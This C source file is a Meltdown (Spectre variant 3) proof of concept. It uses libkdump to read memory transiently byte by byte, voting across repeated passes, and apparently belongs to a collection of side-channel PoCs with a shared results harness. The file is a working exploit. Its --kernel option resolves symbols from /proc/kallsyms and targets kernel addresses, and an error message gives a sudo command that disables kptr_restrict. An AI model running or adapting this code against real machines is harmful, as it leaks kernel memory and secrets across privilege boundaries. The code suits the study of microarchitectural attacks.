#include "libkdump.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sched.h>
#include "poc.h"

const char *strings[] = {
    "If you can read this, at least the auto configuration is working. "
    "Generating witty test message... Go ahead with the real exploit if you "
    "dare. Have a good day. Welcome to the wonderful world of "
    "microarchitectural attacks. Pay no attention to the content of this "
    "string. Please wait while we steal your secrets... Would you like fries "
    "with that? (insert random quote here) Don't panic... Wait, do you smell "
    "something burning? How did you get here? This message is longer than "
    "upstream's 64 bytes on purpose: it keeps plenty of leakable material "
    "for any --attempts value in use. Trace length is sized by --max-trials "
    "passes per byte, not by the string length.",
    "Go ahead with the real exploit if you dare",
    "Have a good day.",
    "Welcome to the wonderful world of microarchitectural attacks",
    "Pay no attention to the content of this string",
    "Please wait while we steal your secrets...",
    "Would you like fries with that?",
    "(insert random quote here)",
    "Don't panic...",
    "Wait, do you smell something burning?",
    "How did you get here?"};

/* Resolve a kernel symbol's address from /proc/kallsyms. Requires root (or
 * kptr_restrict==0); without it every address reads back as 0. */
static unsigned long long kallsyms_lookup(const char *sym)
{
  FILE *f = fopen("/proc/kallsyms", "r");
  char line[512], name[256], type;
  unsigned long long addr;

  if (!f)
    return 0;
  while (fgets(line, sizeof(line), f)) {
    if (sscanf(line, "%llx %c %255s", &addr, &type, name) == 3 &&
        strcmp(name, sym) == 0) {
      fclose(f);
      return addr;
    }
  }
  fclose(f);
  return 0;
}

int main(int argc, char *argv[]) {
  struct poc_options options;
  libkdump_config_t config;
  const char *kernel_sym = NULL;
  unsigned long long kernel_addr = 0;
  const char *target_str;
  size_t base;
  unsigned n;
  struct poc_result result;
  char **filtered;
  int nf = 0;

  /* --kernel SYM|0xADDR : attack a KERNEL address. This is what makes the
   * load fault, which is the precondition for any speculation at all. Without
   * it the PoC reads its own .rodata and never enters a transient window.
   * poc_parse() does not know the flag, so strip it first. */
  filtered = calloc((size_t)argc + 1, sizeof(*filtered));
  if (!filtered)
    return 2;
  filtered[nf++] = argv[0];
  for (int i = 1; i < argc; i++) {
    if (!strcmp(argv[i], "--kernel") && i + 1 < argc)
      kernel_sym = argv[++i];
    else
      filtered[nf++] = argv[i];
  }
  filtered[nf] = NULL;
  options = poc_parse(nf, filtered, 4);
  /* --max-trials is the per-byte pass budget. Upstream sized the trace by
   * leaking ~264 bytes at one read each; the unified collection requests
   * 4 bytes like every other PoC family and buys its ~2000 sampler samples
   * with passes per byte instead. Cap keeps a bare run at the collection
   * shape (same pattern as spectrev2's cap). */
  if (options.max_trials > 40)
    options.max_trials = 40;
  free(filtered);

  if (kernel_sym) {
    if (!strncmp(kernel_sym, "0x", 2))
      kernel_addr = strtoull(kernel_sym, NULL, 0);
    else
      kernel_addr = kallsyms_lookup(kernel_sym);
    if (!kernel_addr) {
      fprintf(stderr, "meltdown: cannot resolve '%s' from /proc/kallsyms.\n"
              "  /proc/kallsyms needs root, or kptr_restrict=0:\n"
              "    sudo sh -c 'echo 0 > /proc/sys/kernel/kptr_restrict'\n"
              "  then re-run.\n", kernel_sym);
      return 2;
    }
    target_str = NULL;
    base = (size_t)kernel_addr;
  } else {
    target_str = strings[0];
    base = (size_t)target_str;
  }

  config = libkdump_get_autoconfig();
  libkdump_init(config);

  n = options.attempts;
  if (target_str && n > strlen(target_str))
    n = strlen(target_str);
  if (n > 256)
    n = 256;
  result = poc_results(n, n);

  for (unsigned index = 0; index < n; index++) {
    /* One libkdump_read already majority-votes three faulting measurements;
     * re-read the same byte max_trials times and vote across passes so the
     * trace length follows the budget, not the string length. A read that
     * accepted no measurement returns 0: that is a failure, not a value. */
    unsigned votes[256] = {0};
    for (unsigned pass = 0; pass < options.max_trials; pass++) {
      int value = libkdump_read(base + index);
      if (value >= 1 && value <= 255)
        votes[value]++;
    }
    int best = 1;
    for (int v = 2; v < 256; v++)
      if (votes[v] > votes[best])
        best = v;
    result.attempted++;
    if (votes[best] == 0) {
      result.unresolved++;
      result.values[index] = 0xff;
    } else {
      result.values[index] = (unsigned char)best;
      if (target_str && best == (unsigned char)target_str[index])
        result.correct++;
    }
  }

  libkdump_cleanup();
  return poc_report("spectrev3", "byte", &result);
}
